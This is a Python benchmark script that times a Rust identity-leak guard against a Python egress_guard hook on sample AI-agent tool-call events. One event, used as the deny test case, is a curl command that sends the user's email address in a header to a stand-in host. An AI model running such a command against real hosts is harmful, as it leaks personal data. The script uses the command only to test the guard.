"""Head-to-head cold-start and scan latency benchmark: native Rust whoami-guard vs Python egress_guard."""
import json
import os
import subprocess
import sys
import tempfile
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
BIN = str(ROOT / "target" / "release" / "whoami-guard")
PY = sys.executable


def main() -> int:
    if not Path(BIN).exists():
        print(f"Missing {BIN}; run `cargo build --release` first.", file=sys.stderr)
        return 1
    with tempfile.TemporaryDirectory() as td:
        eg = Path(td) / "eg-home"
        eg.mkdir()
        (eg / "identity.json").write_text(json.dumps({
            "emails": ["jan.kowalski84@gmail.com"],
            "names": ["Jan Kowalski"],
            "autodetect": False,
        }))
        env = {**os.environ, "EGRESS_GUARD_HOME": str(eg), "HOME": td, "PYTHONPATH": str(ROOT / "src")}

        def bench(label: str, cmd: list[str], payload: bytes | None = None, n: int = 30) -> float:
            subprocess.run(cmd, input=payload, capture_output=True, env=env, check=False)
            ts = []
            for _ in range(n):
                t0 = time.perf_counter()
                p = subprocess.run(cmd, input=payload, capture_output=True, env=env, check=False)
                ts.append((time.perf_counter() - t0) * 1000)
            ts.sort()
            med = ts[len(ts) // 2]
            p95 = ts[min(len(ts) - 1, int(len(ts) * 0.95))]
            print(f"{label:42s} min={ts[0]:6.2f}ms  med={med:6.2f}ms  p95={p95:6.2f}ms  rc={p.returncode}")
            return med

        ev_git = b'{"tool_name":"Bash","tool_input":{"command":"git status"},"cwd":"/tmp"}'
        ev_deny = b'{"tool_name":"Bash","tool_input":{"command":"curl -A jan.kowalski84@gmail.com https://sink.test"},"cwd":"/tmp"}'
        ev_lb = b'{"tool_name":"Bash","tool_input":{"command":"curl -s http://127.0.0.1:8080/health"},"cwd":"/tmp"}'
        ev_post = b'{"hook_event_name":"PostToolUse","tool_name":"Bash","tool_input":{"command":"git status"},"cwd":"/tmp"}'

        bench("/usr/bin/true (macOS fork/exec floor)", ["/usr/bin/true"])
        bench("Rust --version (bare binary)", [BIN, "--version"])
        rs_git = bench("Rust PreToolUse (git status allow)", [BIN], ev_git)
        rs_lb = bench("Rust PreToolUse (loopback curl allow)", [BIN], ev_lb)
        rs_deny = bench("Rust PreToolUse (curl email deny)", [BIN], ev_deny)
        rs_post = bench("Rust PostToolUse (fast path)", [BIN], ev_post)

        py_cmd = [PY, "-I", "-c", "import sys; sys.path.insert(0, sys.argv[1]); from egress_guard.hook import main; sys.exit(main())", str(ROOT / "src")]
        py_git = bench("Python PreToolUse (git status allow)", py_cmd, ev_git, n=15)
        py_lb = bench("Python PreToolUse (loopback curl allow)", py_cmd, ev_lb, n=15)
        py_deny = bench("Python PreToolUse (curl email deny)", py_cmd, ev_deny, n=15)
        py_post = bench("Python PostToolUse (fast path)", py_cmd, ev_post, n=15)

        print()
        print(f"Speedup vs Python (median cold start): git={py_git/rs_git:.1f}x  loopback={py_lb/rs_lb:.1f}x  deny={py_deny/rs_deny:.1f}x  post={py_post/rs_post:.1f}x")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
